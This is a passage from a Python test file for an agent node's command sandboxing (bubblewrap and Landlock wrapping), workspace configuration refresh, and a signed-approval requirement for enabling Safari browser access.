    monkeypatch.setattr(confine.osutil, "is_windows", lambda: True)
    monkeypatch.setattr(confine.osutil, "shell_argv", lambda c, s: ["cmd", "/c", c])
    w = confine.wrap("dir", confine.Policy([], [], []), None)
    assert w.mode == "checked" and w.preexec is None
    assert confine.wrap("dir", confine.Policy([], [], []), None, "off").mode == "off"


def test_wrap_linux_modes(monkeypatch):
    monkeypatch.setattr(confine.osutil, "is_windows", lambda: False)
    monkeypatch.setattr(confine.osutil, "shell_argv", lambda c, s: ["/bin/sh", "-c", c])
    monkeypatch.setattr(confine.sys, "platform", "linux")
    pol = confine.Policy([], [], [])
    monkeypatch.setattr(confine, "landlock_ruleset", lambda p: None)
    monkeypatch.setattr(confine, "bwrap_argv", lambda a, p: ["bwrap", *a])
    w = confine.wrap("ls", pol, None)
    assert w.mode == "os" and w.argv[0] == "bwrap"
    monkeypatch.setattr(confine, "bwrap_argv", lambda a, p: None)
    assert confine.wrap("ls", pol, None).mode == "checked"
    closed = []
    monkeypatch.setattr(confine, "landlock_ruleset", lambda p: 99)
    monkeypatch.setattr(confine.os, "close", lambda fd: closed.append(fd))
    monkeypatch.setattr(confine, "_landlock_restrict", lambda fd: (lambda: None))
    w = confine.wrap("ls", pol, None)
    assert w.mode == "os" and w.pass_fds == (99,) and w.preexec is not None


def test_config_refresh_picks_up_cli_add(tmp_path):
    home, d = tmp_path / "h", tmp_path / "d"
    d.mkdir()
    running = Config(home=home, use_keychain=False)
    running.save()
    assert running.refresh() is False
    cli = Config.load(home)
    real = cli.add_workspace(str(d))
    cli.node_id, cli.policy.require_signed_approvals = "other-id", False
    cli.policy.approval_timeout_s = 5
    cli.save()
    node_id = running.node_id
    assert running.refresh() is True and running.workspaces == [real]
    assert running.node_id == node_id and running.policy.require_signed_approvals is True and running.policy.approval_timeout_s == 5
    assert running.refresh() is False
    (home / "config.json").write_text("{not json")
    assert running.refresh() is False and running.workspaces == [real]
    (home / "config.json").unlink()
    assert running.refresh() is False and running.workspaces == [real]


def test_dispatcher_sees_workspace_added_after_start(tmp_path):
    home, d = tmp_path / "h", tmp_path / "d"
    d.mkdir()
    (d / "f.txt").write_text("hi")
    cfg = Config(home=home, use_keychain=False)
    cfg.save()
    disp = Dispatcher(cfg, notify=_noop, computer=Computer(home, driver=FakeDriver()))
    call = lambda cid: run(disp.invoke({"call_id": cid, "tool": "file.read", "args": {"path": str(d / "f.txt")}}))
    assert call("r1")["result"]["error"]["code"] == "no_workspaces"
    other = Config.load(home)
    other.add_workspace(str(d))
    other.save()
    assert call("r2")["ok"] is True                      # a new call (a repeated call_id is answered from the first run)
    assert call("r1")["result"]["error"]["code"] == "no_workspaces"


def test_folders_set_does_not_drop_cli_added_folder(tmp_path):
    home, a, b = tmp_path / "h", tmp_path / "a", tmp_path / "b"
    a.mkdir(); b.mkdir()
    cfg = Config(home=home, use_keychain=False)
    ra = cfg.add_workspace(str(a))
    cfg.save()
    other = Config.load(home)
    rb = other.add_workspace(str(b))
    other.save()
    api = LocalApi(home, Computer(home, driver=FakeDriver()), LocalApprovals(), config=cfg)
    run(api.handle({"op": "folders.set", "path": ra, "on": False}))
    saved = Config.load(home)
    assert saved.workspaces == [rb] and saved.paused_workspaces == [ra]


def test_browsers_set_needs_proof_to_enable_and_not_to_disable(tmp_path):
    """The Mac app's Safari switch (replaces `browser enable safari` in a terminal): on needs Touch ID, off does not."""
    import asyncio
    from hermes_node.approver import Approver
    from hermes_node.config import Config
    from hermes_node.local_api import LocalApi
    from test_signed_approvals import NODE, SoftSigner, enroll, op_proof
    home = tmp_path / "home"; home.mkdir()
    cfg = Config(home=home)
    approver, signer = Approver(home, NODE), SoftSigner()
    enroll(approver, signer)
    api = LocalApi(home, Computer(home, driver=FakeDriver()), LocalApprovals(), approver=approver, config=cfg)
    with pytest.raises(ToolError) as ei:                                         # on without proof: refused
        asyncio.run(api.handle({"op": "browsers.set", "browser": "safari", "on": True}))
    assert ei.value.code == "proof_required" and cfg.browsers == []
    bad = op_proof(approver, signer, "browsers.set", {"browser": "safari", "on": False})
    with pytest.raises(ToolError):                                               # a proof for "off" cannot turn it on
        asyncio.run(api.handle({"op": "browsers.set", "browser": "safari", "on": True, "proof": bad}))
    proof = op_proof(approver, signer, "browsers.set", {"browser": "safari", "on": True})
    r = asyncio.run(api.handle({"op": "browsers.set", "browser": "safari", "on": True, "proof": proof}))
    assert r == {"browsers": ["safari"]} and cfg.browsers == ["safari"]
    assert Config.load(home).browsers == ["safari"]                              # saved
    st = asyncio.run(api.handle({"op": "status"}))
    assert st["browsers"] == ["safari"]
    r = asyncio.run(api.handle({"op": "browsers.set", "browser": "safari", "on": False}))   # off: no proof
    assert r == {"browsers": []} and Config.load(home).browsers == []
    with pytest.raises(ToolError) as ei:
        asyncio.run(api.handle({"op": "browsers.set", "browser": "chrome", "on": False}))
    assert ei.value.code == "invalid_args"
    from hermes_node import approver as ap
    assert ap.params_text("browsers.set", {"browser": "safari", "on": True}) == "safari\non"   # ApproverTests pins the Swift side
